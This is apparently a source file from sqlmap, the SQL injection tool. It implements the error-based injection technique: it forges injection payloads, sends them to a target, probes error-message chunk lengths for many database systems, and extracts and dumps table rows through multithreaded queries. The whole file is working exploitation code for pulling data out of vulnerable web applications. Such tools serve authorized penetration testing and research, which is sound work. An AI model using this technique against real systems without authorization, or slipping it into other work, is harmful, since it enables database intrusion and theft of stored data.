#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

from __future__ import print_function

import re
import time

from lib.core.agent import agent
from lib.core.bigarray import BigArray
from lib.core.common import Backend
from lib.core.common import calculateDeltaSeconds
from lib.core.common import dataToStdout
from lib.core.common import decodeIdentificator
from lib.core.common import decodeDbmsHexValue
from lib.core.common import extractRegexResult
from lib.core.common import firstNotNone
from lib.core.common import flattenValue
from lib.core.common import getConsoleWidth
from lib.core.common import getPartRun
from lib.core.common import getTechnique
from lib.core.common import getTechniqueData
from lib.core.common import hashDBRetrieve
from lib.core.common import hashDBWrite
from lib.core.common import incrementCounter
from lib.core.common import initTechnique
from lib.core.common import isDBMSVersionAtLeast
from lib.core.common import isListLike
from lib.core.common import isNumPosStrValue
from lib.core.common import listToStrValue
from lib.core.common import maskNested
from lib.core.common import stripOrderBy
from lib.core.common import unArrayizeValue
from lib.core.common import wasLastResponseHTTPError
from lib.core.common import zeroDepthSearch
from lib.core.compat import xrange
from lib.core.convert import decodeHex
from lib.core.convert import getUnicode
from lib.core.convert import htmlUnescape
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.data import queries
from lib.core.dicts import FROM_DUMMY_TABLE
from lib.core.enums import DBMS
from lib.core.enums import HASHDB_KEYS
from lib.core.enums import HTTP_HEADER
from lib.core.exception import SqlmapDataException
from lib.core.settings import CHECK_ZERO_COLUMNS_THRESHOLD
from lib.core.settings import DUMP_SCALAR_REGEX
from lib.core.settings import MAX_ERROR_CHUNK_LENGTH
from lib.core.settings import MAX_FAILED_ROWS
from lib.core.settings import MIN_ERROR_CHUNK_LENGTH
from lib.core.settings import PARTIAL_VALUE_MARKER
from lib.core.settings import ROTATING_CHARS
from lib.core.settings import SQL_SCALAR_REGEX
from lib.core.settings import TURN_OFF_RESUME_INFO_LIMIT
from lib.core.settings import UNICODE_ENCODING
from lib.core.threads import getCurrentThreadData
from lib.core.threads import runThreads
from lib.core.unescaper import unescaper
from lib.request.connect import Connect as Request
from lib.utils.progress import ProgressBar
from lib.utils.safe2bin import safecharencode
from thirdparty import six

def _oneShotErrorUse(expression, field=None, chunkTest=False):
    offset = 1
    rotator = 0
    partialValue = None
    threadData = getCurrentThreadData()
    hashDBKey = "%s%s%s" % (conf.hexConvert or "", field if field and field in (conf.binaryFields or []) else "", expression)  # Note: otherwise, (possibly corrupted) value of a plain retrieval would be resumed
    retVal = hashDBRetrieve(hashDBKey, checkConf=True)

    if retVal and PARTIAL_VALUE_MARKER in retVal:
        partialValue = retVal = retVal.replace(PARTIAL_VALUE_MARKER, "")
        logger.info("resuming partial value: '%s'" % _formatPartialContent(partialValue))
        offset += len(partialValue)

    threadData.resumed = retVal is not None and not partialValue

    if any(Backend.isDbms(dbms) for dbms in (DBMS.MYSQL, DBMS.MSSQL, DBMS.SYBASE, DBMS.ORACLE, DBMS.FIREBIRD, DBMS.DB2, DBMS.ACCESS)) and kb.errorChunkLength is None and not chunkTest and not kb.testMode:
        debugMsg = "searching for error chunk length..."
        logger.debug(debugMsg)

        seen = set()
        current = MAX_ERROR_CHUNK_LENGTH
        while current >= MIN_ERROR_CHUNK_LENGTH:
            testChar = str(current % 10)

            if Backend.isDbms(DBMS.ORACLE) or Backend.isDbms(DBMS.FIREBIRD):
                testQuery = "RPAD('%s',%d,'%s')" % (testChar, current, testChar)
            elif Backend.isDbms(DBMS.ACCESS):
                testQuery = "STRING(%d,'%s')" % (current, testChar)
            else:
                testQuery = "%s('%s',%d)" % ("REPEAT" if Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.DB2) else "REPLICATE", testChar, current)
                # chunk length is the channel's CHAR capacity (hex-independent); a hex-wrapped probe doubles
                # the length and mis-detects (pins to the minimum), so probe plain even under --hex
                testQuery = "SELECT %s%s" % (testQuery, FROM_DUMMY_TABLE.get(Backend.getIdentifiedDbms(), ""))

            result = unArrayizeValue(_oneShotErrorUse(testQuery, chunkTest=True))
            seen.add(current)

            if (result or "").startswith(testChar):
                if result == testChar * current:
                    kb.errorChunkLength = current
                    break
                else:
                    result = re.search(r"\A\w+", result).group(0)
                    candidate = len(result) - len(kb.chars.stop)
                    current = candidate if candidate != current and candidate not in seen else current - 1
            else:
                current = current // 2

        if kb.errorChunkLength:
            hashDBWrite(HASHDB_KEYS.KB_ERROR_CHUNK_LENGTH, kb.errorChunkLength)
        else:
            kb.errorChunkLength = 0

    if retVal is None or partialValue:
        repeated = False
        chunkLength = kb.errorChunkLength

        try:
            while True:
                check = r"(?si)%s(?P<result>.*?)%s" % (kb.chars.start, kb.chars.stop)
                trimCheck = r"(?si)%s(?P<result>[^<\n]*)" % kb.chars.start
                chunked = False

                if field:
                    nulledCastedField = agent.nullAndCastField(field)

                    if any(Backend.isDbms(dbms) for dbms in (DBMS.MYSQL, DBMS.MSSQL, DBMS.SYBASE, DBMS.ORACLE, DBMS.FIREBIRD, DBMS.DB2, DBMS.ACCESS)) and not re.search(r"\bCOUNT\(|\bCASE\b", field) and chunkLength and not chunkTest:
                        extendedField = re.search(r"[^ ,]*%s[^ ,]*" % re.escape(field), expression).group(0)
                        if extendedField != field:  # e.g. MIN(surname)
                            nulledCastedField = extendedField.replace(field, nulledCastedField)
                            field = extendedField
                        nulledCastedField = re.sub(r"(?i) AS \w+\Z", "", nulledCastedField)  # Note: alias (e.g. TYPE_NAME(...) AS type_name) is not allowed inside of a function call
                        nulledCastedField = queries[Backend.getIdentifiedDbms()].substring.query % (nulledCastedField, offset, chunkLength)
                        chunked = True

                # Forge the error-based SQL injection request
                vector = getTechniqueData().vector
                query = agent.prefixQuery(vector)
                query = agent.suffixQuery(query)
                injExpression = agent.replaceField(expression, field, nulledCastedField) if field else expression
                if Backend.isDbms(DBMS.ACCESS) and not zeroDepthSearch(injExpression, " FROM "):    # Note: FROM is mandatory inside of a subquery there
                    injExpression = re.sub(r"(?i)\ASELECT\s+", "", injExpression)
                injExpression = unescaper.escape(injExpression)
                injExpression = query.replace("[QUERY]", injExpression)
                payload = agent.payload(newValue=injExpression)

                # Perform the request
                page, headers, _ = Request.queryPage(payload, content=True, raise404=False)

                incrementCounter(getTechnique())

                if page and conf.noEscape:
                    page = re.sub(r"('|\%%27)%s('|\%%27).*?('|\%%27)%s('|\%%27)" % (kb.chars.start, kb.chars.stop), "", page)

                # Parse the returned page to get the exact error-based
                # SQL injection output
                output = firstNotNone(
                    extractRegexResult(check, page),
                    extractRegexResult(check, threadData.lastHTTPError[2] if wasLastResponseHTTPError() else None),
                    extractRegexResult(check, listToStrValue((headers[header] for header in headers if header.lower() != HTTP_HEADER.URI.lower()) if headers else None)),
                    extractRegexResult(check, threadData.lastRedirectMsg[1] if threadData.lastRedirectMsg and threadData.lastRedirectMsg[0] == threadData.lastRequestUID else None)
                )

                if output is not None:
                    output = getUnicode(output)
                else:
                    trimmed = firstNotNone(
                        extractRegexResult(trimCheck, page),
                        extractRegexResult(trimCheck, threadData.lastHTTPError[2] if wasLastResponseHTTPError() else None),
                        extractRegexResult(trimCheck, listToStrValue((headers[header] for header in headers if header.lower() != HTTP_HEADER.URI.lower()) if headers else None)),
                        extractRegexResult(trimCheck, threadData.lastRedirectMsg[1] if threadData.lastRedirectMsg and threadData.lastRedirectMsg[0] == threadData.lastRequestUID else None)
                    )

                    # Note: multi-byte characters take more space than the ones used for the calculation of the chunk length (e.g. EXTRACTVALUE() on MySQL)
                    if trimmed and chunked and chunkLength > 1:
                        chunkLength //= 2
                        continue

                    # Note: message is being cut at the character it can't represent (e.g. emoji or NUL on MariaDB), hence value has to be re-fetched in its hexadecimal form
                    if trimmed is not None and chunked and not any((conf.hexConvert, conf.noCast)) and hasattr(queries[Backend.getIdentifiedDbms()], "hex"):
                        retVal = "%s\\xff" % (retVal or "")
                        break

                    if trimmed:
                        if not chunkTest:
                            warnMsg = "possible server trimmed output detected "
                            warnMsg += "(due to its length and/or content): "
                            warnMsg += safecharencode(trimmed)
                            logger.warning(warnMsg)

                        if not kb.testMode:
                            check = r"(?P<result>[^<>\n]*?)%s" % kb.chars.stop[:2]
                            output = extractRegexResult(check, trimmed, re.IGNORECASE)

                            if not output:
                                check = r"(?P<result>[^\s<>'\"]+)"
                                output = extractRegexResult(check, trimmed, re.IGNORECASE)
                            else:
                                output = output.rstrip()

                if output is not None:
                    Request.checkInband(payload)
                elif not chunkTest and not kb.testMode and not kb.bruteMode and (not Request.checkInband() or not repeated):
                    repeated = True     # Note: response could have been a temporary one (e.g. overloaded server), while otherwise value would be silently lost
                    continue

                # Note: Firebird represents all control and non-ASCII bytes inside of its error message in form of #xNN (e.g. #xc5#xa1)
                if output and Backend.isDbms(DBMS.FIREBIRD):
                    output = re.sub(r"(?:#x[0189a-f][0-9a-f])+", lambda match: getUnicode(decodeHex(match.group(0).replace("#x", "")), conf.encoding or UNICODE_ENCODING), output)

                # Note: H2 escapes special characters inside of its error message (e.g. newline as \000a, while backslashes and double quotes are being doubled)
                elif output and Backend.isDbms(DBMS.H2) and isDBMSVersionAtLeast("2"):
                    output = re.sub(r"(?i)\\\\|\"\"|\\(?:\+([0-9a-f]{6})|([0-9a-f]{4}))", lambda match: decodeHex(match.group(match.lastindex).zfill(8)).decode("utf-32-be", "replace") if match.lastindex else match.group(0)[0], output)

                if any(Backend.isDbms(dbms) for dbms in (DBMS.MYSQL, DBMS.MSSQL, DBMS.SYBASE, DBMS.ORACLE, DBMS.FIREBIRD, DBMS.DB2, DBMS.ACCESS)):
                    if offset == 1:
                        retVal = output
                    else:
                        retVal += output if output else ''

                    # Note: characters outside of BMP (e.g. emoji) are counted as two in UTF-16 (e.g. SUBSTRING() on Microsoft SQL Server)
                    # and ones being possibly decoded from a longer HTML entity (e.g. value itself containing &nbsp;) as (up to) ten
                    if output and chunkLength and sum(10 if ord(_) > 127 or _ in "<>&\"'" else 1 for _ in output) >= chunkLength and not chunkTest:
                        offset += chunkLength
                    else:
                        break

                    if output and conf.verbose in (1, 2) and not any((conf.api, kb.bruteMode)):
                        if kb.fileReadMode:
                            dataToStdout(_formatPartialContent(output).replace(r"\n", "\n").replace(r"\t", "\t"))
                        elif offset > 1:
                            rotator += 1

                            if rotator >= len(ROTATING_CHARS):
                                rotator = 0

                            dataToStdout("\r%s\r" % ROTATING_CHARS[rotator])
                else:
                    retVal = output
                    break
        except:
            if retVal is not None:
                hashDBWrite(hashDBKey, "%s%s" % (retVal, PARTIAL_VALUE_MARKER))
            raise

        retVal = decodeDbmsHexValue(retVal) if conf.hexConvert and not chunkTest else retVal

        if isinstance(retVal, six.string_types) and not conf.hexConvert:
            # Note: textual pages are already HTML decoded at this point (i.e. '&lt;' is a part of the value itself)
            if kb.disableHtmlDecoding or "text/" not in ((headers or {}).get(HTTP_HEADER.CONTENT_TYPE) or ""):
                retVal = htmlUnescape(retVal)

            retVal = retVal.replace("<br>", "\n")

            # Note: SQLite's error message of JSON_EXTRACT (e.g. "bad JSON path: '...'") quotes the (path) value by doubling its single quotes
            if Backend.isDbms(DBMS.SQLITE) and "JSON_EXTRACT" in (getTechniqueData().vector or ""):
                retVal = retVal.replace("''", "'")

        retVal = _errorReplaceChars(retVal)

        if retVal is not None:
            hashDBWrite(hashDBKey, retVal)

    else:
        _ = "(?si)%s(?P<result>.*?)%s" % (kb.chars.start, kb.chars.stop)
        retVal = extractRegexResult(_, retVal) or retVal

    return safecharencode(retVal) if kb.safeCharEncode else retVal

def _errorFields(expression, expressionFields, expressionFieldsList, num=None, emptyFields=None, suppressOutput=False):
    values = []
    origExpr = None

    width = getConsoleWidth()
    threadData = getCurrentThreadData()

    for field in expressionFieldsList:
        output = None

        if field.startswith("ROWNUM "):
            continue

        if isinstance(num, int):
            origExpr = expression
            expression = agent.limitQuery(num, expression, field, expressionFieldsList[0])

        if "ROWNUM" in expressionFieldsList:
            expressionReplaced = expression
        else:
            expressionReplaced = agent.replaceFields(expression, expressionFields, field)

        output = " " if emptyFields and field in emptyFields else _oneShotErrorUse(expressionReplaced, field)

        if not kb.threadContinue:
            return None

        if not any((suppressOutput, kb.bruteMode)):
            if kb.fileReadMode and output and output.strip():
                print()
            elif output is not None and not (threadData.resumed and kb.suppressResumeInfo) and not (emptyFields and field in emptyFields):
                status = "[%s] [INFO] %s: '%s'" % (time.strftime("%X"), "resumed" if threadData.resumed else "retrieved", output if kb.safeCharEncode else safecharencode(output))

                if len(status) > width and not conf.noTruncate:
                    status = "%s..." % status[:width - 3]

                dataToStdout("%s\n" % status)

        if isinstance(num, int):
            expression = origExpr

        values.append(output)

    return values

def _errorReplaceChars(value):
    """
    Restores safely replaced characters
    """

    retVal = value

    if value:
        # Note: in a single pass, as otherwise a marker could be wrongly recognized between the two adjacent ones (e.g. 'qaqbqaq' with both 'qaq' and 'qbq' being markers)
        _ = {kb.chars.space: " ", kb.chars.dollar: "$", kb.chars.at: "@", kb.chars.hash_: "#", kb.chars.backslash: "\\"}
        retVal = re.sub('|'.join(_), lambda match: _[match.group(0)], retVal)

    return retVal

def _formatPartialContent(value):
    """
    Prepares (possibly hex-encoded) partial content for safe console output
    """

    if value and isinstance(value, six.string_types):
        try:
            value = decodeHex(value, binary=False)
        except:
            pass
        finally:
            value = safecharencode(value)

    return value

def errorUse(expression, dump=False):
    """
    Retrieve the output of a SQL query taking advantage of the error-based
    SQL injection vulnerability on the affected parameter.
    """

    initTechnique(getTechnique())

    abortedFlag = False
    count = None
    emptyFields = []
    start = time.time()
    startLimit = 0
    stopLimit = None
    value = None

    _, _, _, _, _, expressionFieldsList, expressionFields, _ = agent.getFields(expression)

    # Set kb.partRun in case the engine is called from the API or a JSON report is being collected
    kb.partRun = getPartRun(alias=False) if (conf.api or conf.reportJson) else None

    # We have to check if the SQL query might return multiple entries
    # and in such case forge the SQL limiting the query output one
    # entry at a time
    # NOTE: we assume that only queries that get data from a table can
    # return multiple entries
    if not re.search(DUMP_SCALAR_REGEX if dump else SQL_SCALAR_REGEX, expression, re.I) and ((dump and (conf.limitStart or conf.limitStop)) or (" FROM " in expression.upper() and ((Backend.getIdentifiedDbms() not in FROM_DUMMY_TABLE) or (Backend.getIdentifiedDbms() in FROM_DUMMY_TABLE and not expression.upper().endswith(FROM_DUMMY_TABLE[Backend.getIdentifiedDbms()]))) and ("(CASE" not in expression.upper() or "WHEN use" in expression or " FROM " in maskNested(expression).upper()))):
        expression, limitCond, topLimit, startLimit, stopLimit = agent.limitCondition(expression, dump)

        if limitCond:
            # Count the number of SQL query entries output. NOTE: always COUNT(*) (row count); a single
            # field must NOT use COUNT(field) as that excludes NULLs and would drop NULL-valued rows from
            # the dump (e.g. a column whose value is NULL on some rows).
            countedExpression = stripOrderBy(agent.replaceField(expression, expressionFields, queries[Backend.getIdentifiedDbms()].count.query % '*'))

            _, _, _, _, _, _, countedExpressionFields, _ = agent.getFields(countedExpression)
            count = unArrayizeValue(_oneShotErrorUse(countedExpression, countedExpressionFields))

            if isNumPosStrValue(count):
                if isinstance(stopLimit, int) and stopLimit > 0:
                    stopLimit = min(int(count), int(stopLimit))
                else:
                    stopLimit = int(count)

                    debugMsg = "used SQL query returns "
                    debugMsg += "%d %s" % (stopLimit, "entries" if stopLimit > 1 else "entry")
                    logger.debug(debugMsg)

            elif count and not count.isdigit():
                warnMsg = "it was not possible to count the number "
                warnMsg += "of entries for the SQL query provided. "
                warnMsg += "sqlmap will assume that it returns only "
                warnMsg += "one entry"
                logger.warning(warnMsg)

                stopLimit = 1

            elif not isNumPosStrValue(count):
                if not count:
                    warnMsg = "the SQL query provided does not "
                    warnMsg += "return any output"
                    logger.warning(warnMsg)
                else:
                    value = []  # for empty tables
                return value

            if startLimit and startLimit >= stopLimit:  # Note: nothing left past the offset
                return []

            if isNumPosStrValue(count) and int(count) > 1:
                # NOTE: the ORDER BY clause is deliberately NOT stripped here. This path fetches each column
                # of a row in a separate LIMIT/OFFSET query, so dropping ORDER BY would let the per-column
                # offsets resolve to different physical rows and silently misalign cells across the row. Huge
                # tables are handled cheaply and safely by keyset (seek) pagination (see plugins/generic/entries.py).
                # For the same reason it has to be added if missing (e.g. in 'SELECT user,authentication_string FROM mysql.user'
                # retrieval of a single column can be done by using an index, thus having a different order of rows).
                if len(expressionFieldsList) > 1 and Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL, DBMS.SQLITE) and not re.search(r"(?i)\bORDER BY\b|\bDISTINCT\b", expression) and not any(_.isdigit() for _ in expressionFieldsList):
                    ordered = "%s ORDER BY %s" % (expression, ','.join(re.sub(r"(?i) AS \w+\Z", "", _) for _ in expressionFieldsList))
                    countField = queries[Backend.getIdentifiedDbms()].count.query % '*'

                    # Note: values of some types can't be ordered (e.g. JSON on PostgreSQL)
                    if _oneShotErrorUse("SELECT %s FROM (%s LIMIT 1) x" % (countField, ordered), countField) == '1':
                        expression = ordered

                # Note: sorting (by the order of retrieval itself) prevents Oracle from using a different access path for each of the columns
                elif len(expressionFieldsList) > 1 and Backend.isDbms(DBMS.ORACLE) and not re.search(r"(?i)\bORDER BY\b|\bDISTINCT\b", expression):
                    expression = "%s ORDER BY ROWNUM" % expression

                numThreads = min(conf.threads, (stopLimit - startLimit))

                threadData = getCurrentThreadData()

                try:
                    threadData.shared.limits = iter(xrange(startLimit, stopLimit))
                except OverflowError:
                    errMsg = "boundary limits (%d,%d) are too large. Please rerun " % (startLimit, stopLimit)
                    errMsg += "with switch '--fresh-queries'"
                    raise SqlmapDataException(errMsg)

                threadData.shared.value = BigArray()
                threadData.shared.buffered = []
                threadData.shared.counter = 0
                threadData.shared.lastFlushed = startLimit - 1
                threadData.shared.showEta = conf.eta and (stopLimit - startLimit) > 1

                if threadData.shared.showEta:
                    threadData.shared.progress = ProgressBar(maxValue=(stopLimit - startLimit))

                if kb.dumpTable and (len(expressionFieldsList) < (stopLimit - startLimit) > CHECK_ZERO_COLUMNS_THRESHOLD):
                    for field in expressionFieldsList:
                        if _oneShotErrorUse("SELECT COUNT(%s) FROM %s" % (field, kb.dumpTable)) == '0':
                            emptyFields.append(field)
                            debugMsg = "column '%s' of table '%s' will not be " % (decodeIdentificator(field), decodeIdentificator(kb.dumpTable))
                            debugMsg += "dumped as it appears to be empty"
                            logger.debug(debugMsg)

                if stopLimit > TURN_OFF_RESUME_INFO_LIMIT:
                    kb.suppressResumeInfo = True
                    debugMsg = "suppressing possible resume console info because of "
                    debugMsg += "large number of rows. It might take too long"
                    logger.debug(debugMsg)

                try:
                    def errorThread():
                        threadData = getCurrentThreadData()

                        while kb.threadContinue:
                            with kb.locks.limit:
                                try:
                                    threadData.shared.counter += 1
                                    num = next(threadData.shared.limits)
                                except StopIteration:
                                    break

                            output = _errorFields(expression, expressionFields, expressionFieldsList, num, emptyFields, threadData.shared.showEta)

                            if not kb.threadContinue:
                                break

                            if output and isListLike(output) and len(output) == 1:
                                output = unArrayizeValue(output)

                            with kb.locks.value:
                                index = None
                                if threadData.shared.showEta:
                                    threadData.shared.progress.progress(threadData.shared.counter)
                                for index in xrange(1 + len(threadData.shared.buffered)):
                                    if index < len(threadData.shared.buffered) and threadData.shared.buffered[index][0] >= num:
                                        break
                                threadData.shared.buffered.insert(index or 0, (num, output))
                                while threadData.shared.buffered and threadData.shared.lastFlushed + 1 == threadData.shared.buffered[0][0]:
                                    threadData.shared.lastFlushed += 1
                                    threadData.shared.value.append(threadData.shared.buffered[0][1])
                                    del threadData.shared.buffered[0]

                                if not kb.dumpTable and threadData.shared.counter >= MAX_FAILED_ROWS and all(_ is None for _ in flattenValue([threadData.shared.value, [_[1] for _ in threadData.shared.buffered]])):
                                    break

                    runThreads(numThreads, errorThread)

                except KeyboardInterrupt:
                    abortedFlag = True
                    warnMsg = "user aborted during enumeration. sqlmap "
                    warnMsg += "will display partial output"
                    logger.warning(warnMsg)

                finally:
                    if not (abortedFlag and conf.api and kb.dumpTable):  # Note: next page of rows continues after the last retrieved one, hence there must be no gaps
                        threadData.shared.value.extend(_[1] for _ in sorted(threadData.shared.buffered))
                    value = threadData.shared.value
                    kb.suppressResumeInfo = False

    if not value and not abortedFlag:
        if Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.ORACLE):
            expression = stripOrderBy(expression)  # Note: can't be used inside of a (non-limited) subquery

        value = _errorFields(expression, expressionFields, expressionFieldsList)

    if value and isListLike(value):
        if len(value) == 1 and isinstance(value[0], (six.string_types, type(None))):
            value = unArrayizeValue(value)
        elif len(value) > 1 and stopLimit == 1:
            value = [value]

    duration = calculateDeltaSeconds(start)

    if not kb.bruteMode:
        debugMsg = "performed %d quer%s in %.2f seconds" % (kb.counters[getTechnique()], 'y' if kb.counters[getTechnique()] == 1 else "ies", duration)
        logger.debug(debugMsg)

    return value
